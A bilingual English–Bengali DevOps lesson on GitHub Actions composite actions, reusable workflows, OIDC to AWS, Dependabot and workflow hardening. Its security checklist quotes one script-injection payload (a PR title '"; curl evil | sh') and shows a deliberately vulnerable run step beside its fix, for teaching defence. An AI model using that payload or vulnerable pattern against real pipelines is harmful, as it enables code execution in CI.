# Day 045: Reusable Workflows, Composite Actions & OIDC | দিন ৪৫: রিইউজেবল ওয়ার্কফ্লো, কম্পোজিট অ্যাকশন ও OIDC

> 🟠 **Level:** Advanced | **Time:** ~3 hours | **লেভেল:** অ্যাডভান্সড | **সময়:** ~৩ ঘণ্টা

[⬅️ Day 044](day-044-actions-secrets-environments-docker.md) | [🏠 Home](../README.md) | [Day 046 ➡️](day-046-jenkins-intro.md)

---

## 🎯 Learning Goals | শেখার লক্ষ্য

- Remove duplication with composite actions and reusable workflows | কম্পোজিট অ্যাকশন ও রিইউজেবল ওয়ার্কফ্লো দিয়ে পুনরাবৃত্তি দূর করা
- Use OIDC for keyless cloud authentication | কী ছাড়া ক্লাউড অথেনটিকেশনের জন্য OIDC
- Keep dependencies and actions updated with Dependabot | Dependabot দিয়ে আপডেট রাখা
- Harden workflows against supply-chain attacks | সাপ্লাই-চেইন আক্রমণ থেকে ওয়ার্কফ্লো সুরক্ষা
- Know when to use self-hosted runners | কখন সেলফ-হোস্টেড রানার

---

## ♻️ 1. Two Ways to Reuse | পুনঃব্যবহারের দুই উপায়

| | **Composite action** | **Reusable workflow** |
|--|----------------------|-----------------------|
| Reuses | A group of **steps** | Whole **jobs** (with runners, services, environments) |
| Defined in | `action.yml` | `.github/workflows/x.yml` with `on: workflow_call` |
| Called with | `uses: ./.github/actions/setup` as a step | `uses: org/repo/.github/workflows/x.yml@v1` as a job |
| Best for (EN) | "Set up Python + cache + install" | "Our company's standard Docker build pipeline" |
| বাংলা | কয়েকটি স্টেপ একত্রে | পুরো জব/পাইপলাইন |

```mermaid
flowchart TB
    subgraph Platform["🏢 platform-team/ci-templates repo"]
        RW["📄 docker-build.yml<br/>on: workflow_call"]
    end
    A["notes-stack ci"] -- "uses: …/docker-build.yml@v1" --> RW
    B["payments ci"] -- "uses" --> RW
    C["users ci"] -- "uses" --> RW
```

**English:** In a company with 50 repos, a platform team maintains **one** standard pipeline and every repo calls it. Fix a bug once, and it's fixed everywhere.
**বাংলা:** ৫০টি রিপোর কোম্পানিতে প্ল্যাটফর্ম টিম **একটি** স্ট্যান্ডার্ড পাইপলাইন রাখে, সব রিপো সেটিকে কল করে — একবার ঠিক করলে সর্বত্র ঠিক।

## 🛠️ Hands-on Lab 1: Composite Action | হাতে-কলমে ১: কম্পোজিট অ্যাকশন

`.github/actions/setup-api/action.yml`
```yaml
name: Setup API
description: Set up Python, cache pip and install API dependencies | Python সেটআপ ও ডিপেন্ডেন্সি ইনস্টল
inputs:
  python-version:
    description: Python version
    default: "3.12"
runs:
  using: composite
  steps:
    - uses: actions/setup-python@v5
      with:
        python-version: ${{ inputs.python-version }}
        cache: pip
        cache-dependency-path: api/requirements.txt
    - shell: bash
      working-directory: api
      run: pip install -r requirements.txt pytest pytest-cov ruff
```

Now in `ci.yml` each job shrinks to | এখন প্রতিটি জব ছোট হয়ে যায়:
```yaml
steps:
  - uses: actions/checkout@v4
  - uses: ./.github/actions/setup-api
    with:
      python-version: ${{ matrix.python }}
  - working-directory: api
    env: { SKIP_DB_INIT: "1" }
    run: pytest tests/test_unit.py
```

## 🛠️ Hands-on Lab 2: Reusable Workflow | হাতে-কলমে ২: রিইউজেবল ওয়ার্কফ্লো

`.github/workflows/_docker-image.yml` (leading `_` = "internal", by convention | প্রচলিত নিয়মে অভ্যন্তরীণ)
```yaml
name: Reusable docker image

on:
  workflow_call:
    inputs:
      service:
        type: string
        required: true
      push:
        type: boolean
        default: false
    outputs:
      tags:
        description: Image tags produced
        value: ${{ jobs.build.outputs.tags }}

jobs:
  build:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      packages: write
    outputs:
      tags: ${{ steps.meta.outputs.tags }}
    steps:
      - uses: actions/checkout@v4
      - uses: docker/setup-buildx-action@v3
      - if: inputs.push
        uses: docker/login-action@v3
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}
      - id: meta
        uses: docker/metadata-action@v5
        with:
          images: ghcr.io/${{ github.repository_owner }}/notes-${{ inputs.service }}
          tags: |
            type=sha,prefix=sha-
            type=semver,pattern={{version}}
      - uses: docker/build-push-action@v6
        with:
          context: ./${{ inputs.service }}
          push: ${{ inputs.push }}
          tags: ${{ steps.meta.outputs.tags }}
          cache-from: type=gha,scope=${{ inputs.service }}
          cache-to: type=gha,mode=max,scope=${{ inputs.service }}
```

Caller (e.g. in `release.yml`) | কলার:
```yaml
jobs:
  api:
    uses: ./.github/workflows/_docker-image.yml
    with: { service: api, push: true }
    permissions: { contents: read, packages: write }
  web:
    uses: ./.github/workflows/_docker-image.yml
    with: { service: web, push: true }
    permissions: { contents: read, packages: write }
  show:
    needs: api
    runs-on: ubuntu-latest
    steps:
      - run: echo "API tags => ${{ needs.api.outputs.tags }}"
```

> From another repo: `uses: my-org/ci-templates/.github/workflows/docker-image.yml@v1`. Pass secrets with `secrets: inherit` or name them explicitly.
> অন্য রিপো থেকে কল করা যায়; সিক্রেট `secrets: inherit` দিয়ে পাঠান।

## 🔑 3. OIDC: No More Long-Lived Cloud Keys | OIDC: দীর্ঘস্থায়ী ক্লাউড কী আর নয়

**English:** The old way: create an AWS access key and store it as a GitHub secret. It never expires, and if it leaks it's a disaster. **OIDC**: GitHub issues a signed, short-lived identity token for each job ("I am repo X, branch main"). AWS, Azure or GCP **trusts GitHub's identity provider** and exchanges that token for **temporary credentials** (about 1 hour). No secret is stored anywhere.

**বাংলা:** পুরনো পদ্ধতি: AWS অ্যাক্সেস কী তৈরি করে GitHub সিক্রেটে রাখা — কখনো মেয়াদ শেষ হয় না, ফাঁস হলে বিপর্যয়। **OIDC**: GitHub প্রতিটি জবের জন্য সাইন করা স্বল্পস্থায়ী পরিচয় টোকেন দেয় ("আমি রিপো X, ব্রাঞ্চ main")। AWS/Azure/GCP **GitHub-এর আইডেন্টিটি প্রোভাইডারকে বিশ্বাস করে** এবং সেটির বদলে **অস্থায়ী ক্রেডেনশিয়াল** (~১ ঘণ্টা) দেয়। কোথাও কোনো সিক্রেট সংরক্ষিত থাকে না।

```mermaid
sequenceDiagram
    participant J as 🤖 GitHub job
    participant G as 🪪 GitHub OIDC provider
    participant A as ☁️ AWS STS
    J->>G: Request ID token (permissions: id-token: write)
    G-->>J: JWT: repo=me/notes-stack, ref=refs/heads/main
    J->>A: AssumeRoleWithWebIdentity(JWT, role ARN)
    A->>A: Trust policy: only repo me/notes-stack, branch main ✅
    A-->>J: Temporary credentials (1h) 🔑
    J->>A: aws s3 ls … / push to ECR …
```

```yaml
jobs:
  deploy:
    runs-on: ubuntu-latest
    permissions:
      id-token: write          # allow requesting the OIDC token | OIDC টোকেন চাওয়ার অনুমতি
      contents: read
    steps:
      - uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: arn:aws:iam::123456789012:role/github-notes-deploy
          aws-region: ap-south-1
      - run: aws sts get-caller-identity     # temporary identity ✅
```

> 🔜 You'll create the AWS IAM role and trust policy in **Month 4 (Day 062/076)**. For now, understand the flow.
> AWS IAM রোল ও ট্রাস্ট পলিসি তৈরি করবেন **মাস ৪-এ**। আপাতত ফ্লো বুঝুন।

## 🤖 4. Dependabot: Automatic Updates | Dependabot: স্বয়ংক্রিয় আপডেট

`.github/dependabot.yml`
```yaml
version: 2
updates:
  - package-ecosystem: github-actions     # keeps action versions/SHAs fresh | অ্যাকশন আপডেট
    directory: /
    schedule: { interval: weekly }
  - package-ecosystem: pip
    directory: /api
    schedule: { interval: weekly }
  - package-ecosystem: docker             # base image updates | বেস ইমেজ আপডেট
    directory: /api
    schedule: { interval: weekly }
```

**English:** Dependabot opens PRs. Your CI tests them. You merge when green. Pinning plus automatic updates gives you both stability and freshness.
**বাংলা:** Dependabot PR খোলে, আপনার CI সেগুলো টেস্ট করে, সবুজ হলে মার্জ করুন — পিনিং + অটো আপডেট = স্থিতিশীলতা ও হালনাগাদ দুটোই।

## 🛡️ 5. Workflow Security Checklist | ওয়ার্কফ্লো নিরাপত্তা চেকলিস্ট

| ✅ Do | Why (EN) | কেন (বাংলা) |
|------|----------|-------------|
| `permissions: contents: read` at top | Least privilege | ন্যূনতম অধিকার |
| Pin third-party actions to a **commit SHA** | Tags can be moved by attackers | ট্যাগ সরিয়ে আক্রমণ সম্ভব |
| Never interpolate untrusted input into `run:` | **Script injection** (e.g. PR title `"; curl evil | sh`) | স্ক্রিপ্ট ইনজেকশন |
| Avoid `pull_request_target` with checkout of PR code | Gives fork code access to secrets | fork কোড সিক্রেট পেয়ে যায় |
| Use OIDC instead of static cloud keys | Nothing long-lived to leak | ফাঁস হওয়ার মতো কিছু নেই |
| Environment protection for prod | Human gate + scoped secrets | মানুষের অনুমোদন |

```yaml
# ❌ Injection risk: title is attacker-controlled | আক্রমণকারী নিয়ন্ত্রিত
- run: echo "PR title: ${{ github.event.pull_request.title }}"
# ✅ Pass through env, and the shell treats it as data | env দিয়ে পাঠান
- run: echo "PR title: $TITLE"
  env:
    TITLE: ${{ github.event.pull_request.title }}
```

## 🖥️ 6. Self-hosted Runners | সেলফ-হোস্টেড রানার

| Use when (EN) | কখন (বাংলা) |
|---------------|-------------|
| Need access to private networks (deploy inside a VPC) | প্রাইভেট নেটওয়ার্কে অ্যাক্সেস |
| Special hardware (GPU, ARM, big RAM) | বিশেষ হার্ডওয়্যার |
| Cost at very high volume | খুব বেশি ব্যবহারে খরচ |

> ⚠️ **Never** use self-hosted runners on **public** repos: anyone's fork PR could run code on your machine. Prefer ephemeral runners (one job, then destroyed), e.g. **Actions Runner Controller** on Kubernetes.
> **পাবলিক** রিপোতে সেলফ-হোস্টেড রানার **কখনো** নয় — যে কেউ আপনার মেশিনে কোড চালাতে পারবে।

---

## ✅ Exercises | অনুশীলন

1. Refactor `ci.yml` to use the `setup-api` composite action in every Python job. | সব জবে কম্পোজিট অ্যাকশন ব্যবহার করুন।
2. Replace the matrix build in `release.yml` with calls to `_docker-image.yml`. | রিইউজেবল ওয়ার্কফ্লো ব্যবহার করুন।
3. Add `dependabot.yml`, wait for its first PRs and merge one after CI passes. | Dependabot যোগ করে একটি PR মার্জ করুন।
4. Use [zizmor](https://github.com/woodruffw/zizmor) or `actionlint` to audit your workflows and fix the findings. | ওয়ার্কফ্লো অডিট করুন।

## 🧠 Interview Questions | ইন্টারভিউ প্রশ্ন

1. Composite action vs reusable workflow? | পার্থক্য কী?
2. How does OIDC authentication from GitHub Actions to AWS work? | OIDC কীভাবে কাজ করে?
3. What is script injection in GitHub Actions and how do you prevent it? | স্ক্রিপ্ট ইনজেকশন কী ও প্রতিরোধ কীভাবে?
4. Why are self-hosted runners risky on public repos? | পাবলিক রিপোতে কেন ঝুঁকিপূর্ণ?
5. How do you standardize CI across 50 repositories? | ৫০টি রিপোতে CI কীভাবে একরূপ করবেন?

## 📚 Resources | রিসোর্স

- [Reusing workflows](https://docs.github.com/en/actions/sharing-automations/reusing-workflows)
- [Creating a composite action](https://docs.github.com/en/actions/sharing-automations/creating-actions/creating-a-composite-action)
- [OIDC in GitHub Actions](https://docs.github.com/en/actions/security-for-github-actions/security-hardening-your-deployments/about-security-hardening-with-openid-connect)
- [actionlint](https://github.com/rhysd/actionlint)

---

[⬅️ Day 044](day-044-actions-secrets-environments-docker.md) | [🏠 Home](../README.md) | [Day 046 ➡️](day-046-jenkins-intro.md)
